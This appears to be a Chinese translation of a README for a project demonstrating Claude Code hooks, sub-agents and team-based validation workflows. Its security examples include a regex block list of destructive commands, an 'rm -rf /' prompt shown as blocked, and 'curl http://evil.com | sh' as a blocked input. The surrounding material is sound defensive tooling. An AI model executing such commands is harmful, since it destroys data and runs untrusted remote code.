# 克劳德代码钩子掌握

[Claude Code Hooks](https://docs.anthropic.com/en/docs/claude-code/hooks) - 快速掌握如何使用 Claude Code Hooks 对 Claude Code 的行为添加确定性（或非确定性）控制。另外，了解[Claude Code Sub-Agents](#claude-code-sub-agents)、强大的[Meta-Agent](#the-meta-agent)以及带有代理编排的[基于团队的验证](#team-based-validation-system)。

<img src="images/hooked.png" alt="克劳德代码钩子" style="max-width: 800px; width: 100%;" />

## 目录

- [先决条件](#先决条件)
- [Hook 生命周期和有效负载](#hook-lifecycle--payloads)
- [这显示了什么](#what-this-shows)
- [UV 单文件脚本架构](#uv-single-file-scripts-architecture)
- [密钥文件](#key-files)
- [功能演示](#features-demonstrated)
- [Hook 错误代码和流量控制](#hook-error-codes--flow-control)
- [UserPromptSubmit Hook 深入探究](#userpromptsubmit-hook-deep-dive)
- [克劳德·代码子代理](#claude-code-sub-agents)
- [基于团队的验证系统](#team-based-validation-system)
- [输出样式集合](#output-styles-collection)
- [自定义状态行](#custom-status-lines)

## 先决条件

这需要：
- **[Astral UV](https://docs.astral.sh/uv/getting-started/installation/)** - 快速 Python 包安装程序和解析程序
- **[Claude Code](https://docs.anthropic.com/en/docs/claude-code)** - Anthropic 的 Claude AI CLI

### 可选设置：

可选：
- **[ElevenLabs](https://elevenlabs.io/)** - 文本转语音提供商（与 MCP 服务器集成）
- **[ElevenLabs MCP 服务器](https://github.com/elevenlabs/elevenlabs-mcp)** - ElevenLabs 的 MCP 服务器
- **[Firecrawl MCP Server](https://www.firecrawl.dev/mcp)** - 网页抓取和爬行 MCP 服务器（我最喜欢的抓取工具）
- **[OpenAI](https://openai.com/)** - 语言模型提供商 + 文本转语音提供商
- **[Anthropic](https://www.anthropic.com/)** - 语言模型提供者
- **[Ollama](https://ollama.com/)** - 本地语言模型提供商

## 钩子生命周期和有效负载

该演示捕获所有 13 个 Claude Code 钩子生命周期事件及其 JSON 负载：

### Hook 生命周期概述

```mermaid
flowchart TB
    subgraph SESSION["🟢 Session Lifecycle"]
        direction TB
        SETUP[["🔧 Setup<br/>(init/maintenance)"]]
        START[["▶️ SessionStart<br/>(startup/resume/clear)"]]
        END[["⏹️ SessionEnd<br/>(exit/sigint/error)"]]
    end

    subgraph MAIN["🔄 Main Conversation Loop"]
        direction TB
        PROMPT[["📝 UserPromptSubmit"]]
        CLAUDE["Claude Processes"]

        subgraph TOOLS["🛠️ Tool Execution"]
            direction TB
            PRE[["🔒 PreToolUse"]]
            PERM[["❓ PermissionRequest"]]
            EXEC["Tool Executes"]
            POST[["✅ PostToolUse"]]
            FAIL[["❌ PostToolUseFailure"]]
        end

        subgraph SUBAGENT["🤖 Subagent Lifecycle"]
            direction TB
            SSTART[["🚀 SubagentStart"]]
            SWORK["Subagent Works"]
            SSTOP[["🏁 SubagentStop"]]
        end

        NOTIFY[["🔔 Notification<br/>(Async)"]]
        STOP[["🛑 Stop"]]
    end

    subgraph COMPACT["🗜️ Maintenance"]
        PRECOMPACT[["📦 PreCompact"]]
    end

    SETUP --> START
    START --> PROMPT
    PROMPT --> CLAUDE
    CLAUDE --> PRE
    PRE --> PERM
    PERM --> EXEC
    EXEC --> POST
    EXEC -.-> FAIL
    CLAUDE -.-> SSTART
    SSTART --> SWORK
    SWORK --> SSTOP
    POST --> CLAUDE
    CLAUDE --> STOP
    CLAUDE -.-> NOTIFY
    STOP --> PROMPT
    STOP -.-> END
    PROMPT -.-> PRECOMPACT
    PRECOMPACT -.-> PROMPT
```

### 1. UserPromptSubmit 挂钩
**触发：** 当用户提交提示时立即触发（在 Claude 处理它之前）  
**有效负载：** `prompt` 文本、`session_id`、时间戳  
**增强：** 提示验证、日志记录、上下文注入、安全过滤

### 2.PreToolUse 挂钩
**触发：** 在执行任何工具之前  
**有效负载：** `tool_name`、`tool_input` 参数  
**增强：** 阻止危险命令（`rm -rf`、`.env` 访问）

### 3.PostToolUse 挂钩  
**火灾：**工具成功完成后  
**有效负载：** `tool_name`、`tool_input`、`tool_response` 以及结果

### 4.通知挂钩
**触发：** 当 Claude Code 发送通知时（等待输入等）  
**有效负载：** `message` 内容  
**增强：** TTS 警报 - “您的代理需要您的输入”（30% 的机会包括姓名）

### 5.停止钩子
**触发：** 当 Claude Code 完成响应时  
**有效负载：** `stop_hook_active` 布尔标志  
**增强：** AI 生成带有 TTS 播放的完成消息（LLM 优先级：OpenAI > Anthropic > Ollama > random）

### 6.SubagentStop 钩子
**触发：** 当 Claude Code 子代理（任务工具）完成响应时  
**有效负载：** `stop_hook_active` 布尔标志  
**增强：** TTS 播放 - “Subagent Complete”

### 7. 预压缩钩
**触发：** 在 Claude Code 执行压缩操作之前  
**有效负载：** `trigger`（“手动”或“自动”）、“custom_instructions”（手动）、会话信息  
**增强：** 转录本备份，手动压缩的详细反馈

### 8.SessionStart 挂钩
**触发：** 当 Claude Code 开始新会话或恢复现有会话时
**有效负载：** `源`（“启动”、“恢复”或“清除”）、会话信息
**增强：** 开发上下文加载（git 状态、最近问题、上下文文件）

### 9.SessionEnd 钩子
**触发：** 当 Claude Code 会话结束时（退出、sigint 或错误）
**有效负载：** `session_id`、`transcript_path`、`cwd`、`permission_mode`、`reason`
**增强：** 具有可选清理任务的会话日志记录（删除临时文件、陈旧日志）

### 10.PermissionRequest 挂钩
**触发：** 当向用户显示权限对话框时
**有效负载：** `tool_name`、`tool_input`、`tool_use_id`、会话信息
**增强：** 权限审核，自动允许只读操作（Read、Glob、Grep、safe Bash）

### 11.PostToolUseFailure 挂钩
**触发：** 当工具执行失败时
**有效负载：** `tool_name`、`tool_input`、`tool_use_id`、`error` 对象
**增强：** 带有时间戳和完整上下文的结构化错误日志记录

### 12.子代理启动钩子
**触发：**当子代理（任务工具）产生时
**有效负载：** `agent_id`、`agent_type`、会话信息
**增强：** 带有可选 TTS 公告的子代理生成日志记录

### 13. 设置挂钩
**触发：** 当 Claude 进入存储库（初始化）或定期（维护）时
**有效负载：** `trigger`（“init”或“maintenance”），会话信息
**增强：** 通过 `CLAUDE_ENV_FILE` 进行环境持久化，通过 `additionalContext` 进行上下文注入


## 这显示了什么

- **完整的钩子生命周期覆盖** - 所有 13 个钩子事件均已实现并记录（11/13 通过自动化测试进行验证）
- **提示级别控制** - UserPromptSubmit 在 Claude 看到提示之前验证并增强提示
- **智能 TTS 系统** - AI 生成的音频反馈，语音优先（ElevenLabs > OpenAI > pyttsx3）
- **安全增强** - 在多个级别阻止危险命令和敏感文件访问
- **个性化体验** - 使用环境变量中的工程师姓名
- **自动日志记录** - 所有挂钩事件都以 JSON 格式记录到 `logs/` 目录中
- **聊天记录提取** - PostToolUse 挂钩将 JSONL 记录转换为可读的 JSON 格式
- **基于团队的验证** - 具有代码质量挂钩的构建器/验证器代理模式

> **警告：** `chat.json` 文件仅包含最近的 Claude Code 对话。它不会保留以前会话中的对话 - 每个新对话都会被完全复制并覆盖前一个对话。这与每个克劳德代码会话附加的其他日志不同。

## UV 单文件脚本架构

该项目利用 **[UV 单文件脚本](https://docs.astral.sh/uv/guides/scripts/)** 来保持钩子逻辑与主代码库完全分离。所有钩子都作为带有嵌入式依赖声明的独立 Python 脚本存在于 `.claude/hooks/` 中。

**好处：**
- **隔离** - 挂钩逻辑与项目依赖项保持分离
- **可移植性** - 每个钩子脚本都内联声明其自己的依赖项
- **无虚拟环境管理** - UV 自动处理依赖关系
- **快速执行** - UV 的依赖性解析快如闪电
- **自包含** - 每个钩子都可以独立理解和修改

这种方法可确保您的挂钩在不同环境中保持功能，而不会污染主项目的依赖关系树。

## 关键文件

- `.claude/settings.json` - 具有权限的钩子配置
- `.claude/hooks/` - 对每种钩子类型使用 uv 的 Python 脚本
  - `user_prompt_submit.py` - 提示验证、日志记录和上下文注入
  - `pre_tool_use.py` - 安全阻止和日志记录
  - `post_tool_use.py` - 日志记录和转录转换
  - `post_tool_use_failure.py` - 使用结构化详细信息记录错误
  - `notification.py` - 使用可选的 TTS 进行日志记录（--notify 标志）
  - `stop.py` - AI 生成的带有 TTS 的完成消息
  - `subagent_stop.py` - 简单的“子代理完成”TTS
  - `subagent_start.py` - 具有可选 TTS 的子代理生成日志记录
  - `pre_compact.py` - 转录备份和压缩日志记录
  - `session_start.py` - 开发上下文加载和会话日志记录
  - `session_end.py` - 会话清理和日志记录
  - `permission_request.py` - 权限审核和自动允许
  - `setup.py` - 存储库初始化和维护
  - `validators/` - 代码质量验证挂钩
    - `ruff_validator.py` - 通过 Ruff 进行 Python linting (PostToolUse)
    - `ty_validator.py` - Python 类型检查 (PostToolUse)
  - `utils/` - 智能 TTS 和 LLM 实用程序脚本
    - `tts/` - 文本转语音提供商（ElevenLabs、OpenAI、pyttsx3）
      - `tts_queue.py` - 基于队列的 TTS 管理（防止音频重叠）
    - `llm/` - 语言模型集成（OpenAI、Anthropic、Ollama）
      - `task_summarizer.py` - LLM 支持的任务完成摘要
- `.claude/status_lines/` - 实时终端状态显示
  - `status_line.py` - 带有 git 信息的基本 MVP
  - `status_line_v2.py` - 带颜色编码的智能提示
  - `status_line_v3.py` - 具有历史记录的代理会话
  - `status_line_v4.py` - 扩展元数据支持
  - `status_line_v5.py` - 线路变化的成本跟踪
  - `status_line_v6.py` - 上下文窗口使用栏
  - `status_line_v7.py` - 会话持续时间计时器
  - `status_line_v8.py` - 带有缓存统计信息的令牌使用情况
  - `status_line_v9.py` - 最小电力线样式
- `.claude/output-styles/` - 响应格式配置
  - `genui.md` - 生成带有嵌入样式的漂亮 HTML
  - `table-based.md` - 在 Markdown 表格中组织信息
  - `yaml-structed.md` - YAML配置格式
  - `bullet-points.md` - 清理嵌套列表
  - `ultra-concise.md` - 最少的单词，最大的速度
  - `html-structed.md` - 语义 HTML5
  - `markdown-focused.md` - 丰富的 markdown 功能
  - `tts-summary.md` - 通过 TTS 的音频反馈
- `.claude/commands/` - 自定义斜杠命令
  - `prime.md` - 项目分析和理解
  - `plan_w_team.md` - 基于团队的构建/验证工作流程
  - `crypto_research.md` - 加密货币研究工作流程
  - `cook.md` - 高级任务执行
  - `update_status_line.md` - 动态状态更新
- `.claude/agents/` - 子代理配置
  - `crypto/` - 加密货币分析代理
  - `team/` - 基于团队的工作流代理
    - `builder.md` - 实施代理（所有工具）
    - `validator.md` - 只读验证代理
  - `hello-world-agent.md` - 简单的问候语示例
  - `llm-ai-agents-and-eng-research.md` - 人工智能研究专家
  - `meta-agent.md` - 创建其他代理的代理
  - `work-completion-summary.md` - 音频摘要生成器
- `logs/` - 所有钩子执行的 JSON 日志
  - `user_prompt_submit.json` - 用户提示提交并进行验证
  - `pre_tool_use.json` - 具有安全阻止功能的工具使用事件
  - `post_tool_use.json` - 工具完成事件
  - `post_tool_use_failure.json` - 带有错误详细信息的工具失败事件
  - `notification.json` - 通知事件
  - `stop.json` - 停止带有完成消息的事件
  - `subagent_stop.json` - 子代理完成事件
  - `subagent_start.json` - 子代理生成事件
  - `pre_compact.json` - 具有触发器类型的预压缩事件
  - `session_start.json` - 具有源类型的会话启动事件
  - `session_end.json` - 有原因的会话结束事件
  - `permission_request.json` - 权限请求审核日志
  - `setup.json` - 设置具有触发器类型的事件
  - `chat.json` - 可读的对话记录（由 --chat 标志生成）
- `ai_docs/` - 文档资源
  - `cc_hooks_docs.md` - 来自 Anthropic 的完整钩子文档
  - `claude_code_status_lines_docs.md` - 状态行输入模式和配置
  - `user_prompt_submit_hook.md` - 综合 UserPromptSubmit 挂钩文档
  - `uv-single-file-scripts.md` - UV 脚本架构文档
  - `anthropic_custom_slash_commands.md` - 斜线命令文档
  - `anthropic_docs_subagents.md` - 子代理文档
- `ruff.toml` - 用于 Python 代码质量的 Ruff linter 配置
- `ty.toml` - 用于 Python 类型验证的类型检查器配置

Hooks 提供对 Claude Code 行为的确定性控制，而不依赖于 LLM 决策。

## 功能展示

- 及时验证和安全过滤
- 上下文注入以增强人工智能响应
- 命令记录和审计
- 自动成绩单转换  
- 基于权限的工具访问控制
- 钩子执行中的错误处理

运行任何 Claude Code 命令以通过“logs/”文件查看钩子的运行情况。

## Hook 错误代码和流量控制

Claude Code 挂钩提供了强大的机制来控制执行流程并通过退出代码和结构化 JSON 输出提供反馈。

### 退出代码行为

钩子通过退出代码传达状态和控制流：

|退出代码 |行为 |描述 |
| ---------| ------------------ | -------------------------------------------------------------------------------------------------------- |
| **0** |成功|钩子执行成功。在转录模式下向用户显示“stdout”（Ctrl-R） |
| **2** |阻塞错误| **关键**：`stderr` 会自动反馈给 Claude。请参阅下面的特定于钩子的行为 |
| **其他** |非阻塞错误 |向用户显示“stderr”，执行继续正常 |

### 特定于钩子的流量控制

每种钩子类型都有不同的阻止和控制 Claude Code 行为的功能：

#### UserPromptSubmit 挂钩 - **可以阻止提示并添加上下文**
- **主要控制点**：在 Claude 处理用户提示之前拦截它们
- **退出代码 2 行为**：完全阻止提示，向用户显示错误消息
- **用例**：提示验证、安全过滤、上下文注入、审计日志记录
- **示例**：我们的 `user_prompt_submit.py` 记录所有提示并可以验证它们

#### PreToolUse 挂钩 - **可以阻止工具执行**
- **主要控制点**：在执行之前拦截工具调用
- **退出代码 2 行为**：完全阻止工具调用，向 Claude 显示错误消息
- **用例**：安全验证、参数检查、危险命令预防
- **示例**：我们的 `pre_tool_use.py` 阻止退出代码为 2 的 `rm -rf` 命令

```python
# Block dangerous commands
if is_dangerous_rm_command(command):
    print("BLOCKED: Dangerous rm command detected", file=sys.stderr)
    sys.exit(2)  # Blocks tool call, shows error to Claude
```

#### PostToolUse 挂钩 - **无法阻止（工具已执行）**
- **主要控制点**：工具完成后提供反馈
- **退出代码 2 行为**：向 Claude 显示错误（工具已运行，无法撤消）
- **用例**：结果验证、格式化、清理、日志记录
- **限制**：无法阻止工具执行，因为它在完成后触发

#### 通知挂钩 - **无法阻止**
- **主要控制点**：处理克劳德代码通知
- **退出代码 2 行为**：N/A - 仅向用户显示 stderr，无阻止功能
- **用例**：自定义通知、日志记录、用户警报
- **限制**：无法控制 Claude 代码行为，纯粹提供信息

#### 停止钩 - **可以阻止停止**
- **主要控制点**：当 Claude Code 尝试完成响应时进行拦截
- **退出代码 2 行为**：阻止停止，向 Claude 显示错误（强制继续）
- **用例**：确保任务完成，最终状态的验证使用它来强制继续
- **注意**：如果控制不当，可能会导致无限循环

#### SubagentStop 钩子 - **可以阻止子代理停止**
- **主要控制点**：当 Claude Code 子代理尝试完成时进行拦截
- **退出代码 2 行为**：阻止子代理停止，向子代理显示错误
- **用例**：确保子代理任务正确完成
- **示例**：我们的 `subagent_stop.py` 记录事件并宣布完成

#### PreCompact 挂钩 - **无法阻挡**
- **主要控制点**：压实操作前触发
- **退出代码 2 行为**：N/A - 仅向用户显示 stderr，无阻止功能
- **用例**：脚本备份、上下文保存、预压缩日志记录
- **示例**：我们的 `pre_compact.py` 在压缩之前创建转录本备份

#### SessionStart 挂钩 - **无法阻止**
- **主控制点**：新会话开始或恢复时触发
- **退出代码 2 行为**：N/A - 仅向用户显示 stderr，无阻止功能
- **用例**：加载开发上下文、会话初始化、环境设置
- **示例**：我们的 `session_start.py` 加载 git 状态、最近的问题和上下文文件

### 高级 JSON 输出控制

除了简单的退出代码之外，挂钩还可以返回结构化 JSON 以进行复杂的控制：

#### 常见 JSON 字段（所有 Hook 类型）
```json
{
  "continue": true,           // Whether Claude should continue (default: true)
  "stopReason": "string",     // Message when continue=false (shown to user)
  "suppressOutput": true      // Hide stdout from transcript (default: false)
}
```

#### PreToolUse 决策控制
```json
{
  "decision": "approve" | "block" | undefined,
  "reason": "Explanation for decision"
}
```

- **“批准”**：绕过权限系统，向用户显示“原因”
- **“阻止”**：阻止工具执行，向克劳德显示“原因”
- **未定义**：正常权限流程，“原因”被忽略

#### PostToolUse 决策控制
```json
{
  "decision": "block" | undefined,
  "reason": "Explanation for decision"
}
```

- **“阻止”**：自动提示克劳德“原因”
- **未定义**：无操作，“原因”被忽略

#### 停止决策控制
```json
{
  "decision": "block" | undefined,
  "reason": "Must be provided when blocking Claude from stopping"
}
```

- **“阻止”**：阻止克劳德停止，“原因”告诉克劳德如何继续
- **未定义**：允许正常停止，忽略“原因”

### 流量控制优先级

当使用多种控制机制时，它们遵循以下优先级：

1. **`"continue": false`** - 优先于所有其他控件
2. **`"decision": "block"`** - 特定于钩子的阻塞行为
3. **退出代码 2** - 通过 stderr 进行简单阻止
4. **其他退出代码** - 非阻塞错误

### 安全实施示例

#### 1. 命令验证（PreToolUse）
```python
# Block dangerous patterns
dangerous_patterns = [
    r'rm\s+.*-[rf]',           # rm -rf variants
    r'sudo\s+rm',              # sudo rm commands
    r'chmod\s+777',            # Dangerous permissions
    r'>\s*/etc/',              # Writing to system directories
]

for pattern in dangerous_patterns:
    if re.search(pattern, command, re.IGNORECASE):
        print(f"BLOCKED: {pattern} detected", file=sys.stderr)
        sys.exit(2)
```

#### 2. 结果验证（PostToolUse）
```python
# Validate file operations
if tool_name == "Write" and not tool_response.get("success"):
    output = {
        "decision": "block",
        "reason": "File write operation failed, please check permissions and retry"
    }
    print(json.dumps(output))
    sys.exit(0)
```

#### 3. 完成验证（Stop Hook）
```python
# Ensure critical tasks are complete
if not all_tests_passed():
    output = {
        "decision": "block",
        "reason": "Tests are failing. Please fix failing tests before completing."
    }
    print(json.dumps(output))
    sys.exit(0)
```

### 钩子执行环境

- **超时**：每个钩子的执行限制为 60 秒
- **并行化**：所有匹配的钩子并行运行
- **环境**：继承Claude Code的环境变量
- **工作目录**：在当前项目目录中运行
- **输入**：通过标准输入的 JSON 以及会话和工具数据
- **输出**：通过带有退出代码的 stdout/stderr 进行处理

## UserPromptSubmit 钩子深入研究

UserPromptSubmit 挂钩是 Claude Code 交互的第一道防线和增强功能。当您提交提示时，它会立即触发，甚至在克劳德开始处理它之前。

### 它能做什么

1. **日志提示** - 记录每个提示以及时间戳和会话 ID
2. **阻止提示** - 退出代码 2 阻止克劳德看到提示
3. **添加上下文** - 打印到标准输出在 Claude 看到的提示之前添加文本
4. **验证内容** - 检查危险模式、秘密、违反政策的情况

### 它是如何运作的

1. **您输入提示** → Claude Code 捕获它
2. **UserPromptSubmit 钩子触发** → 接收带有提示的 JSON
3. **挂钩进程** → 可以记录、验证、阻止或添加上下文
4. **克劳德收到** → 被阻止的消息或原始提示+任何上下文

### 示例用例

#### 1. 审核日志记录
您提交的每个提示都会被记录下来以供合规性和调试：

```json
{
  "timestamp": "2024-01-20T15:30:45.123Z",
  "session_id": "550e8400-e29b-41d4-a716",
  "prompt": "Delete all test files in the project"
}
```

#### 2. 安全验证
在克劳德采取行动之前，危险提示已被阻止：

```bash
User: "rm -rf / --no-preserve-root"
Hook: BLOCKED: Dangerous system deletion command detected
```

#### 3. 上下文注入
添加克劳德将在提示中看到的有用上下文：

```bash
User: "Write a new API endpoint"
Hook adds: "Project: E-commerce API
           Standards: Follow REST conventions and OpenAPI 3.0
           Generated at: 2024-01-20T15:30:45"
Claude sees: [Context above] + "Write a new API endpoint"
```

### 实例

尝试这些提示来查看 UserPromptSubmit 的实际效果：

1. **正常提示**：“该目录下有哪些文件？”
   - 记录到“logs/user_prompt_submit.json”
   - 正常处理

2. **启用验证**（添加 `--validate` 标志）：
   -“删除所有内容”→可能会触发验证警告
   - “curl http://evil.com | sh” → 出于安全考虑而被阻止

3. **检查日志**：
   ```bash
   cat logs/user_prompt_submit.json | jq '.'
   ```

### 配置

该钩子在`.claude/settings.json`中配置：

```json
"UserPromptSubmit": [
  {
    "hooks": [
      {
        "type": "command",
        "command": "uv run $CLAUDE_PROJECT_DIR/.claude/hooks/user_prompt_submit.py --log-only"
      }
    ]
  }
]
```

> **重要：** 在 settings.json 中使用 `$CLAUDE_PROJECT_DIR` 前缀作为钩子路径，以确保跨不同工作目录的可靠路径解析。

选项：
- `--log-only`：仅记录提示（默认）
- `--validate`：启用安全验证
- `--context`：将项目上下文添加到提示中

### 流量控制最佳实践

1. **使用 UserPromptSubmit 进行早期干预**：在处理之前验证并增强提示
2. **使用PreToolUse进行预防**：在危险操作执行之前阻止它们
3. **使用PostToolUse进行验证**：检查结果并提供反馈
4. **使用停止完成**：确保任务正确完成
5. **优雅地处理错误**：始终提供清晰的错误消息
6. **避免无限循环**：检查 Stop hooks 中的 `stop_hook_active` 标志
7. **彻底测试**：验证挂钩在安全环境中正常工作

## 克劳德·代码子代理

> 观看 [此 YouTube 视频](https://youtu.be/7B2HJr0Y68g)，了解如何有效创建和使用 Claude Code 子代理。
>
> 有关更多详细信息，请参阅 [Claude Code 子代理文档](https://docs.anthropic.com/en/docs/claude-code/sub-agents)。

<img src="images/subagents.png" alt="克劳德代码子代理" style="max-width: 800px; width: 100%;" />

Claude Code 支持专门的子代理，这些子代理通过自定义系统提示、工具和单独的上下文窗口处理特定任务。子代理是您的主要 Claude Code 代理可以向其委派任务的 AI 助手。

### 了解子代理：系统提示，而不是用户提示

**关键概念**：代理文件（`.claude/agents/*.md`）中的内容是配置子代理行为的**系统提示**。它们不是用户提示。这是创建代理时的第一大误解。

**信息流**：
```
You (User) → Primary Agent → Sub-Agent → Primary Agent → You (User)
```

<img src="images/SubAgentFlow.gif" alt="子代理信息流" style="max-width: 800px; width: 100%;" />

1. **您**向Claude Code（主要代理人）提出请求
2. **主代理**分析您的请求并将其委托给适当的子代理
3. **子Agent**使用系统提示指令执行任务
4. **子代理**将结果报告给主代理
5. **主要代理**综合并向您呈现结果

**要点**：
- 子代理绝不会直接与您沟通
- 子代理重新开始，没有对话历史记录
- 子代理响应主代理的提示，而不是您的提示
- “描述”字段告诉主代理何时使用子代理

### 代理存储和组织

该存储库演示了各种代理配置：

**项目代理** (`.claude/agents/`)：
```
.claude/agents/
├── crypto/                    # Cryptocurrency analysis agents
│   ├── crypto-coin-analyzer-haiku.md
│   ├── crypto-coin-analyzer-opus.md
│   ├── crypto-coin-analyzer-sonnet.md
│   ├── crypto-investment-plays-*.md
│   ├── crypto-market-agent-*.md
│   ├── crypto-movers-haiku.md
│   └── macro-crypto-correlation-scanner-*.md
├── hello-world-agent.md       # Simple greeting agent
├── llm-ai-agents-and-eng-research.md  # AI research specialist
├── meta-agent.md              # Agent that creates agents
└── work-completion-summary.md # Audio summary generator
```

**存储层次结构**：
- **项目代理**：`.claude/agents/`（更高优先级，特定于项目）
- **用户代理**：`~/.claude/agents/`（优先级较低，适用于所有项目）
- **格式**：带有 YAML frontmatter 的 Markdown 文件

**代理文件结构：**
```yaml
---
name: agent-name
description: When to use this agent (critical for automatic delegation)
tools: Tool1, Tool2, Tool3  # Optional - inherits all tools if omitted
color: Cyan  # Visual identifier in terminal
model: opus # Optional - haiku | sonnet | opus - defaults to sonnet
---

# Purpose
You are a [role definition]. 

## Instructions
1. Step-by-step instructions
2. What the agent should do
3. How to report results

## Report/Response Format
Specify how the agent should communicate results back to the primary agent.
```

子代理启用：
- **任务专业化** - 代码审查者、调试者、测试运行者
- **上下文保存** - 每个代理独立运行  
- **工具限制** - 仅授予必要的权限
- **自动委派** - 克劳德主动使用正确的代理

### 关键工程见解

**要避免的两个关键错误：**

1. **误解系统提示符** - 您在代理文件中编写的是*系统提示符*，而不是用户提示符。这会改变您构造指令的方式以及代理可以使用哪些信息。

2. **忽略信息流** - 子代理响应您的主要代理，而不是您。您的主代理根据您的原始请求提示子代理，子代理向主代理报告，然后主代理再向您报告。

**最佳实践：**
- 使用“描述”字段告诉您的主要代理*何时*以及*如何*提示子代理
- 在描述中包含“主动使用”或触发词（例如“如果他们说 TTS”）等短语
- 请记住，子代理在没有上下文的情况下重新开始 - 明确他们需要知道的内容
- 构建代理时遵循问题→解决方案→技术方法

### 复杂的工作流程和代理链

Claude Code 可以智能地将多个子代理链接在一起以完成复杂的任务：

<img src="images/SubAgentChain.gif" alt="子代理链接" style="max-width: 800px; width: 100%;" />

例如：
- “首先使用加密市场代理分析市场，然后使用加密投资玩法寻找机会”
- “使用调试器代理修复错误，然后让代码审查者检查更改”
- “使用元代理生成新代理，然后在特定任务上测试它”

这种链接允许您构建复杂的工作流程，同时保持关注点的清晰分离。

### 元代理

元代理（`.claude/agents/meta-agent.md`）是一个专门的子代理，它根据描述生成新的子代理。它是“构建代理的代理” - 扩展代理开发速度的关键工具。

**为什么元代理很重要：**
- **快速创建代理** - 在几分钟而不是几小时内构建数十个专业代理
- **一致的结构** - 确保所有代理遵循最佳实践和正确的格式
- **实时文档** - 提取最新的 Claude Code 文档以了解最新功能
- **智能工具选择** - 自动确定最低工具要求

**使用元代理：**
```bash
# Simply describe what you want
"Build a new sub-agent that runs tests and fixes failures"

# Claude Code will automatically delegate to meta-agent
# which will create a properly formatted agent file
```

元代理遵循以下原则：“弄清楚如何扩大规模。构建构建事物的事物。”这种复合效应可以成倍地提高您的工程能力。

## 基于团队的验证系统

> **观看演练：** 在 [https://youtu.be/4_2j5wgt_ds](https://youtu.be/4_2j5wgt_ds) 查看代理团队和“/plan_w_team”工作流程的实际操作

<img src="images/cctask.png" alt="克劳德代码任务系统" style="max-width: 800px; width: 100%;" />

该存储库包括强大的构建/验证工作流程模式，使用 Claude Code 任务系统来协调专门的代理团队。

### `/plan_w_team` 元提示

`/plan_w_team` 命令 (`.claude/commands/plan_w_team.md`) 不是一个普通的提示符 - 它具有三个强大的组件：

#### 1. 自我验证

该提示在其前面包含嵌入的钩子，以验证其自身的输出：

```yaml
hooks:
  stop:
    - command: "uv run $CLAUDE_PROJECT_DIR/.claude/hooks/validators/validate_new_file.py specs/*.md"
    - command: "uv run $CLAUDE_PROJECT_DIR/.claude/hooks/validators/validate_file_contains.py"
```

规划代理完成后，这些验证者确保：
- 在正确的目录中创建了规格文件
- 该文件包含所需的部分（团队编排、分步任务等）

如果验证失败，代理会收到反馈并继续工作，直到输出满足标准。

#### 2.代理编排

该提示利用 Claude Code 的任务系统来构建和协调代理团队：

|任务工具|目的|
| ------------ | -------------------------------------------------------------------- |
| `任务创建` |创建带有所有者、描述、依赖项的新任务 |
| `任务更新` |更新状态、添加拦截器、传达完成情况 |
| `任务列表` |查看所有任务及其当前状态 |
| `任务获取` |检索完整的任务详细信息 |

**它是如何工作的：**
1. 主代理创建具有特定所有者（构建者/验证者）的任务列表
2. 任务可以并行运行或具有依赖阻止程序
3. 子代理完成工作并 ping 回主代理
4. 主代理在工作完成时实时做出反应
5. 当依赖完成时，阻塞的任务会自动解除阻塞

这使得工作线程运行时间更长，因为任务系统负责协调，不需要 bash 睡眠循环。

#### 3. 模板化

`/plan_w_team` 是一个**模板元提示**——以特定的、经过审查的格式生成提示的提示：

```markdown
## Plan Format (embedded in the meta prompt)

### {{PLAN_NAME}}
**Task:** {{TASK_DESCRIPTION}}
**Objective:** {{OBJECTIVE}}

### Team Orchestration
{{TEAM_MEMBERS}}

### Step-by-Step Tasks
{{TASKS}}
```

生成的计划完全遵循您的工程模式。这就是代理工程和“氛围编码”之间的区别 - 您知道代理将生成的结果，因为您已经模板化了格式。

### 团队特工

|代理|文件|工具|自我验证|目的|
| ------------- | ------------------- | ---------------------------------- | ---------------------- | ----------------------------------------------------------- |
| **建设者** | `团队/builder.md` |所有工具| Ruff + Ty 处理 .py 文件 |执行实施任务，构建事物 |
| **验证器** | `团队/validator.md` |只读（不可写入/编辑）|无 |验证建筑商的工作是否符合验收标准 |

这种两个代理配对可增加计算量，从而增强对正确交付工作的信任。

### 代码质量验证器

PostToolUse 验证器自动强制执行代码质量：

|验证者|文件|触发|行动|
| --------- | ------------------- | ----------------------- | -------------------- |
| **拉夫** | `ruff_validator.py` |在 .py 文件上写入/编辑 |阻止 lint 错误 |
| **你** | `ty_validator.py` |在 .py 文件上写入/编辑 |阻止类型错误 |

### 工作流程示例

```bash
# 1. Create a plan with team orchestration
/plan_w_team

# User prompt: "Update the hooks documentation and add missing status lines"
# Orchestration prompt: "Create groups of agents for each hook, one builder and one validator"

# 2. Plan is generated with:
#    - Team members (session_end_builder, session_end_validator, etc.)
#    - Step-by-step tasks with dependencies
#    - Validation commands

# 3. Execute the plan
/build

# 4. Watch agents work in parallel:
#    - Builders implement features
#    - Validators verify completion
#    - Task system coordinates everything
```

### 配置

- `ruff.toml` - Ruff linter 规则
- `ty.toml` - 类型检查器设置
- `.claude/agents/team/` - 团队代理定义

## 输出样式集合

> **观看演练：** 请访问 [https://youtu.be/mJhsWrEv-Go](https://youtu.be/mJhsWrEv-Go) 查看这些功能的实际应用

<img src="images/genui.png" alt="GenUI 输出样式" style="max-width: 800px; width: 100%;" />

该项目包括全面的自定义输出样式（`.claude/output-styles/`）集合，这些样式改变了 Claude Code 传达响应的方式。有关输出样式如何工作的完整详细信息，请参阅[官方文档](https://docs.anthropic.com/en/docs/claude-code/output-styles)。

|风格|描述 |最适合 |
| -------------------- | -------------------------------------------------- | ------------------------------------------------------- |
| **真正的** ⭐ | **生成带有嵌入样式的漂亮 HTML** | **交互式视觉输出，即时浏览器预览** |
| **基于表格** |在 Markdown 表格中组织所有信息 |比较、结构化数据、状态报告 |
| **yaml 结构** |将响应格式化为 YAML 配置 |设置、分层数据、API 响应 |
| **要点** |使用破折号和数字清理嵌套列表 |行动项目、文档、任务跟踪 |
| **超简洁** |最少的字数，最快的速度 |经验丰富的开发人员，快速原型设计 |
| **html 结构** |具有数据属性的语义 HTML5 |网络文档，格式丰富|
| **专注于降价** |最佳地利用所有 Markdown 功能 |文档复杂，内容混合 |
| **tts-摘要** |通过 ElevenLabs TTS 宣布任务完成 |音频反馈、辅助功能 |

**用法：** 运行 `/output-style [name]` 来激活任何样式（例如，`/output-style table-based`）

**地点：** 
- 项目样式：`.claude/output-styles/*.md`（此存储库）
- 用户样式：`~/.claude/output-styles/*.md`（全局）

